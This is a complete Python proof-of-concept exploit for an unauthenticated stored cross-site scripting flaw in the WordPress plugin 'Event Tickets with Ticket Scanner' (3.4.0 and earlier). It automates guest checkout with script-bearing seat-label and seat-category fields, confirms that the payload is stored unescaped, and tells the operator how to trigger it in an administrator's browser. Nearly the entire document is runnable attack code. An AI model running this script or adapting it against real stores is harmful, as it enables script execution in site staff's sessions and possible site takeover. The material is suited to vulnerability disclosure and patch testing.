#!/usr/bin/env python3
"""
PoC: Unauthenticated stored XSS via seat fields in
"Event Tickets with Ticket Scanner" <= 3.4.0.

The script acts as a guest buyer:
  1. Adds a ticket product to the cart with a crafted seat JSON payload.
  2. Completes checkout (classic WooCommerce checkout).
  3. Prints the ticket URL and checks whether the payload is stored raw.

The victim (admin/staff) then opens the ticket in wp-admin
(Event Tickets -> Ticket Scanner -> expand the ticket row) or opens
the ticket detail page; the payload executes in their browser.

Usage:
  python3 poc.py --url=http://target/wordpress/product/ticket-product/
  python3 poc.py --url=http://target/wordpress/product/ticket-product/ \
      --seat-id=1 --payload="<img src=x onerror=alert(document.domain)>"

Requirements:
  pip install requests

Only use this against systems you are authorized to test.
"""

import argparse
import json
import re
import sys
import time
import urllib.parse

try:
    import requests
except ImportError:
    sys.exit("[-] Missing dependency: pip install requests")


DEFAULT_PAYLOAD = "<img src=x onerror=alert('SEAT_LABEL')>"
DEFAULT_CATEGORY = "<svg onload=alert('SEAT_CATEGORY')>"


class PocError(Exception):
    pass


def log(msg):
    print(msg, flush=True)


def fail(msg):
    raise PocError(msg)


def request(session, method, url, timeout, verify=True, **kwargs):
    try:
        resp = session.request(
            method,
            url,
            timeout=timeout,
            verify=verify,
            allow_redirects=True,
            **kwargs,
        )
    except requests.RequestException as exc:
        fail(f"HTTP request failed for {url}: {exc}")
    if resp.status_code >= 400:
        fail(f"HTTP {resp.status_code} for {url}")
    return resp


def derive_base_url(product_url, html):
    """Return the WordPress home URL, e.g. http://host/wordpress/."""
    # Best: the REST API discovery link.
    match = re.search(
        r"<link[^>]+rel=[\"']https://api\.w\.org/[\"'][^>]+href=[\"']([^\"']+)",
        html,
        re.I,
    )
    if match:
        api = match.group(1)
        if "/wp-json/" in api:
            return api.split("/wp-json/")[0].rstrip("/") + "/"

    # Second best: the wp-content URL in the page.
    match = re.search(r"https?://[^\"'\s<>]+?/wp-content/", html, re.I)
    if match:
        return match.group(0)[: -len("wp-content/")]

    # Fallback for a normal WooCommerce product permalink.
    if "/product/" in product_url:
        return product_url.split("/product/")[0].rstrip("/") + "/"

    parsed = urllib.parse.urlsplit(product_url)
    path = parsed.path
    if not path.endswith("/"):
        path += "/"
    return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, path, "", ""))


def extract_product_id(html, product_url):
    patterns = [
        r"name=[\"']add-to-cart[\"'][^>]*value=[\"'](\d+)[\"']",
        r"value=[\"'](\d+)[\"'][^>]*name=[\"']add-to-cart[\"']",
        r"data-product_id=[\"'](\d+)[\"']",
        r"add-to-cart=(\d+)",
    ]
    for pattern in patterns:
        match = re.search(pattern, html, re.I)
        if match:
            return int(match.group(1))

    query = urllib.parse.parse_qs(urllib.parse.urlsplit(product_url).query)
    if "add-to-cart" in query and query["add-to-cart"][0].isdigit():
        return int(query["add-to-cart"][0])
    return None


def extract_cart_nonce(html):
    tag = re.search(
        r'<input[^>]+name=["\']woocommerce-cart-nonce["\'][^>]*>',
        html,
        re.I,
    )
    if not tag:
        return None
    value = re.search(r'value=["\']([^"\']+)["\']', tag.group(0), re.I)
    return value.group(1) if value else None


def extract_checkout_nonce(html):
    tag = re.search(
        r'<input[^>]+name=["\']woocommerce-process-checkout-nonce["\'][^>]*>',
        html,
        re.I,
    )
    if not tag:
        return None
    value = re.search(r'value=["\']([^"\']+)["\']', tag.group(0), re.I)
    return value.group(1) if value else None


def extract_payment_methods(html):
    return re.findall(
        r'name=["\']payment_method["\'][^>]*value=["\']([^"\']+)["\']',
        html,
        re.I,
    )


def add_to_cart(session, args):
    log("[*] Fetching product page...")
    product_page = request(session, "GET", args.url, args.timeout, args.verify)
    base = derive_base_url(product_page.url, product_page.text)
    log(f"[+] WordPress base URL: {base}")

    product_id = args.product_id or extract_product_id(product_page.text, product_page.url)
    if not product_id:
        fail(
            "Could not determine the WooCommerce product ID. "
            "Pass --product-id=<id> explicitly."
        )
    log(f"[+] Product ID: {product_id}")

    seat = {
        "seat_id": int(args.seat_id),
        "seat_label": args.payload,
        "seat_category": args.category,
        "seat_identifier": args.seat_identifier,
    }
    seat_json = json.dumps([seat], separators=(",", ":"))
    log("[*] Adding ticket to cart with malicious seat JSON...")
    log(f"    payload: {seat_json}")

    # WooCommerce product pages can use either the classic form (POST to the
    # product URL) or a block add-to-cart form. POST to the product URL is the
    # most compatible. Fall back to the ?add-to-cart=... GET form if needed.
    add_data = {
        "add-to-cart": str(product_id),
        "quantity": "1",
        "sasoEventtickets_seat_selection": seat_json,
    }
    add_resp = request(
        session,
        "POST",
        product_page.url,
        args.timeout,
        args.verify,
        data=add_data,
    )
    log(f"[*] Add-to-cart response: HTTP {add_resp.status_code} {add_resp.url}")
    if "has been added to your cart" in add_resp.text:
        log("[+] Store confirmed the add-to-cart action.")

    cart_url = urllib.parse.urljoin(base, "cart/")
    cart_page = request(session, "GET", cart_url, args.timeout, args.verify)
    cart_html = cart_page.text
    log(f"[*] Cart page: HTTP {cart_page.status_code} {cart_page.url} ({len(cart_html)} bytes)")

    # If the product page ignored the POST (some themes/plugins), try the
    # standard WooCommerce query-string endpoint.
    if (
        "Your cart is currently empty" in cart_html
        or 'class="cart-empty' in cart_html
    ):
        log("[!] POST add-to-cart did not populate the cart; trying GET fallback...")
        add_url = urllib.parse.urljoin(base, "?add-to-cart=%d&quantity=1" % product_id)
        add_resp = request(
            session,
            "GET",
            add_url,
            args.timeout,
            args.verify,
            params={"sasoEventtickets_seat_selection": seat_json},
        )
        cart_page = request(session, "GET", cart_url, args.timeout, args.verify)
        cart_html = cart_page.text

    combined = add_resp.text + "\n" + cart_html
    visible = re.sub(r"<script.*?</script>", " ", combined, flags=re.S | re.I)
    visible = re.sub(r"<style.*?</style>", " ", visible, flags=re.S | re.I)
    for notice in (
        "Invalid seat selection",
        "Please select exactly",
        "was selected more than once",
        "is no longer available. Please choose another seat",
    ):
        if notice.lower() in visible.lower():
            fail(
                "The seating validation rejected the request. "
                "Use a valid --seat-id for the product's published seating plan, "
                "or target a product whose seating plan is not published."
            )
    if (
        "Your cart is currently empty" in cart_html
        or 'class="cart-empty' in cart_html
    ):
        fail(
            "The product was not added to the cart. Possible reasons: "
            "the product is not purchasable, the store is in coming-soon mode, "
            "or checkout requires a different product variation."
        )
    log("[+] Product is in the cart.")

    # If the page exposes a cart nonce, keep it for compatibility with setups
    # that require a cart update before checkout.
    cart_nonce = extract_cart_nonce(cart_html)
    if cart_nonce:
        log(f"[+] Cart nonce: {cart_nonce}")

    return base, cart_url, cart_page


def build_address(args):
    if args.email:
        email = args.email
    else:
        email = f"poc+{int(time.time())}@example.com"
    return {
        "first_name": args.first_name,
        "last_name": args.last_name,
        "company": "",
        "address_1": args.address,
        "address_2": "",
        "city": args.city,
        "state": args.state,
        "postcode": args.postcode,
        "country": args.country,
        "email": email,
        "phone": args.phone,
    }


def checkout(session, args, base):
    checkout_url = urllib.parse.urljoin(base, "checkout/")
    log("[*] Loading checkout page...")
    page = request(session, "GET", checkout_url, args.timeout, args.verify)
    html = page.text

    if extract_checkout_nonce(html):
        return classic_checkout(session, args, base, checkout_url, html)

    if (
        "wc-block-checkout" in html
        or "wp-block-woocommerce-checkout" in html
        or "storeApiNonce" in html
    ):
        log("[*] Detected WooCommerce block checkout; using the Store API...")
        return store_api_checkout(session, args, base, html)

    fail(
        "Could not find a classic checkout nonce and could not identify the "
        "block checkout. The checkout page may require login or use a "
        "non-standard layout."
    )


def classic_checkout(session, args, base, checkout_url, html):
    nonce = extract_checkout_nonce(html)

    if "woocommerce-form-login" in html and "guest" not in html.lower():
        log("[!] Checkout may require an account; continuing with billing fields.")

    payment_methods = extract_payment_methods(html)
    payment_method = args.payment_method or (payment_methods[0] if payment_methods else "")
    if payment_method:
        log(f"[+] Payment method: {payment_method}")
    else:
        log("[!] No payment method detected; this works for free/zero-total tickets.")

    address = build_address(args)
    billing = {
        "billing_first_name": address["first_name"],
        "billing_last_name": address["last_name"],
        "billing_country": address["country"],
        "billing_address_1": address["address_1"],
        "billing_city": address["city"],
        "billing_state": address["state"],
        "billing_postcode": address["postcode"],
        "billing_phone": address["phone"],
        "billing_email": address["email"],
    }
    data = dict(billing)
    data.update(
        {
            "shipping_first_name": address["first_name"],
            "shipping_last_name": address["last_name"],
            "shipping_country": address["country"],
            "shipping_address_1": address["address_1"],
            "shipping_city": address["city"],
            "shipping_state": address["state"],
            "shipping_postcode": address["postcode"],
            "order_comments": "",
            "woocommerce-process-checkout-nonce": nonce,
            "_wp_http_referer": urllib.parse.urlsplit(checkout_url).path,
            "woocommerce_checkout_place_order": "Place order",
        }
    )
    if payment_method:
        data["payment_method"] = payment_method
    if 'id="terms"' in html or "name=\"terms\"" in html:
        data["terms"] = "1"

    log("[*] Submitting classic checkout as guest...")
    result = request(
        session,
        "POST",
        checkout_url,
        args.timeout,
        args.verify,
        data=data,
    )

    if "order-received" not in result.url:
        text = re.sub(r"<[^>]+>", " ", result.text)
        text = re.sub(r"\s+", " ", text).strip()
        fail(
            "Checkout did not reach the order-received page. "
            "The store may require payment, login, or additional fields. "
            f"Response snippet: {text[:300]}"
        )

    log(f"[+] Order received: {result.url}")
    return result


def store_api_checkout(session, args, base, checkout_html):
    api = urllib.parse.urljoin(base, "wp-json/wc/store/v1/")
    log("[*] Fetching Store API cart...")
    cart_resp = request(session, "GET", urllib.parse.urljoin(api, "cart"), args.timeout, args.verify)
    try:
        cart = cart_resp.json()
    except ValueError:
        fail("Store API cart response was not valid JSON.")

    if not cart.get("items"):
        fail("Store API reports an empty cart; add-to-cart failed.")

    cart_token = cart_resp.headers.get("Cart-Token")
    if not cart_token:
        fail("Store API did not return a Cart-Token header.")

    nonce = None
    match = re.search(r"storeApiNonce:\s*'([^']+)'", checkout_html)
    if match:
        nonce = match.group(1)
    if not nonce:
        nonce = cart_resp.headers.get("Nonce")
    if not nonce:
        fail("Could not obtain a Store API nonce.")

    payment_methods = cart.get("payment_methods") or []
    payment_method = args.payment_method or (payment_methods[0] if payment_methods else "")
    if cart.get("needs_payment") and not payment_method:
        fail(
            "The cart requires payment but no payment method is available. "
            "Use a free/zero-total ticket or pass --payment-method."
        )
    if payment_method:
        log(f"[+] Payment method: {payment_method}")

    address = build_address(args)
    payload = {
        "billing_address": address,
        "shipping_address": address,
        "customer_note": "",
        "create_account": False,
        "payment_method": payment_method,
        "payment_data": [],
        "extensions": {},
    }
    headers = {
        "Nonce": nonce,
        "Cart-Token": cart_token,
        "Content-Type": "application/json",
    }

    log("[*] Submitting block checkout through the Store API...")
    try:
        response = session.post(
            urllib.parse.urljoin(api, "checkout"),
            json=payload,
            headers=headers,
            timeout=args.timeout,
            verify=args.verify,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        fail(f"Store API checkout request failed: {exc}")

    try:
        result = response.json()
    except ValueError:
        fail(f"Store API checkout returned HTTP {response.status_code} and non-JSON content.")

    if response.status_code >= 400 or result.get("code"):
        fail(
            "Store API checkout failed: "
            + str(result.get("message") or result.get("code") or response.status_code)
        )

    payment_result = result.get("payment_result") or {}
    redirect_url = payment_result.get("redirect_url")
    order_id = result.get("order_id", "?")
    if not redirect_url:
        fail(
            "Store API checkout returned order #%s but no redirect_url. "
            "Open the order manually in wp-admin." % order_id
        )

    log(f"[+] Order #{order_id} created; loading order-received page...")
    order_page = request(session, "GET", redirect_url, args.timeout, args.verify)
    log(f"[+] Order received: {order_page.url}")
    return order_page


def extract_order_id(url):
    match = re.search(r"order-received/(\d+)", url)
    return match.group(1) if match else "?"


def extract_ticket_url(html, base):
    # Absolute link to the bundled ticket endpoint.
    for match in re.finditer(r"https?://[^\"'\s<>]+", html, re.I):
        url = match.group(0).replace("&amp;", "&")
        if "/ticket/" in url and "?pdf" not in url:
            return url

    # Relative link.
    match = re.search(
        r"(/wp-content/plugins/[^\"'\s<>]+?/ticket/[^\"'\s<>]+)",
        html,
        re.I,
    )
    if match:
        return urllib.parse.urljoin(base, match.group(1))

    # Fallback: build from the displayed public ticket number.
    text = re.sub(r"<[^>]+>", " ", html)
    match = re.search(r"Ticket number:\s*([A-Z0-9\-]+)", text, re.I)
    if match:
        return urllib.parse.urljoin(
            base,
            "wp-content/plugins/event-tickets-with-ticket-scanner/ticket/"
            + match.group(1),
        )
    return None


def main():
    parser = argparse.ArgumentParser(
        description="PoC for stored XSS via seat fields in Event Tickets with Ticket Scanner <= 3.4.0"
    )
    parser.add_argument(
        "--url",
        required=True,
        help="WooCommerce product page URL, e.g. http://target/wordpress/product/ticket/",
    )
    parser.add_argument("--product-id", type=int, help="Override the product ID")
    parser.add_argument("--seat-id", default="1", help="Seat ID to send (default: 1)")
    parser.add_argument("--seat-identifier", default="A-1", help="Seat identifier (default: A-1)")
    parser.add_argument(
        "--payload",
        default=DEFAULT_PAYLOAD,
        help="HTML payload for seat_label",
    )
    parser.add_argument(
        "--category",
        default=DEFAULT_CATEGORY,
        help="HTML payload for seat_category",
    )
    parser.add_argument("--timeout", type=int, default=30, help="HTTP timeout in seconds")
    parser.add_argument("--no-verify", action="store_true", help="Disable TLS verification")
    parser.add_argument("--payment-method", help="Payment method ID (default: first on page)")
    parser.add_argument("--email", help="Billing email (default: generated)")
    parser.add_argument("--first-name", default="Poc")
    parser.add_argument("--last-name", default="Test")
    parser.add_argument("--country", default="US")
    parser.add_argument("--address", default="123 Test Street")
    parser.add_argument("--city", default="Testville")
    parser.add_argument("--state", default="CA")
    parser.add_argument("--postcode", default="12345")
    parser.add_argument("--phone", default="5551234567")
    args = parser.parse_args()

    args.verify = not args.no_verify
    if not args.verify:
        import urllib3

        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/131.0.0.0 Safari/537.36"
            )
        }
    )

    log("=" * 72)
    log(" Stored XSS via seat fields - Event Tickets with Ticket Scanner <= 3.4.0")
    log("=" * 72)

    try:
        base, _cart_url, _cart_page = add_to_cart(session, args)
        order_page = checkout(session, args, base)
        order_id = extract_order_id(order_page.url)
        ticket_url = extract_ticket_url(order_page.text, base)

        log("")
        log(f"[+] Order ID: {order_id}")
        if ticket_url:
            log(f"[+] Ticket URL: {ticket_url}")

            log("[*] Verifying the stored payload on the ticket detail page...")
            ticket_page = request(session, "GET", ticket_url, args.timeout, args.verify)
            raw_label = args.payload in ticket_page.text
            raw_category = args.category in ticket_page.text
            log(f"    seat_label stored raw:    {'YES' if raw_label else 'NO'}")
            log(f"    seat_category stored raw: {'YES' if raw_category else 'NO'}")
        else:
            log("[!] Could not extract the ticket URL from the order-received page.")
            log("    Open the order in wp-admin or the customer email to get it.")

        log("")
        log("=" * 72)
        log(" TRIGGER THE XSS (admin/staff side)")
        log("=" * 72)
        log("1. Log in to WordPress as an administrator or staff member.")
        log("2. Open: wp-admin/admin.php?page=event-tickets-with-ticket-scanner")
        log("3. Click 'Ticket Scanner'.")
        log(f"4. Expand the row for order #{order_id} (or the matching ticket row).")
        log("   The seat label is inserted with jQuery .html(); the payload runs.")
        if ticket_url:
            log("   You can also open the ticket detail page directly:")
            log(f"   {ticket_url}")
        log("")
        log("[+] PoC finished. The malicious seat data is stored in the ticket.")
    except PocError as exc:
        log(f"[-] {exc}")
        sys.exit(1)
    except KeyboardInterrupt:
        log("\n[-] Interrupted.")
        sys.exit(130)


if __name__ == "__main__":
    main()
